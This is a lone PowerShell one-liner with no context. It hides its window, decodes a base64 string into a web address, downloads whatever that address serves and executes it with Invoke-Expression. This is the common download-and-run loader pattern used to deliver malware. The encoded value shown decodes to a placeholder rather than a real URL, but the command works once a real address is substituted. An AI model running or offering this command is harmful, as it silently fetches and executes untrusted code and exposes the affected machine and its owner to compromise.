powershell -w hidden -c "$a='SGVsbG8=';$b=[Convert]::FromBase64String($a);$c=[System.Text.Encoding]::UTF8.GetString($b);Invoke-Expression (Invoke-WebRequest -Uri $c).Content"
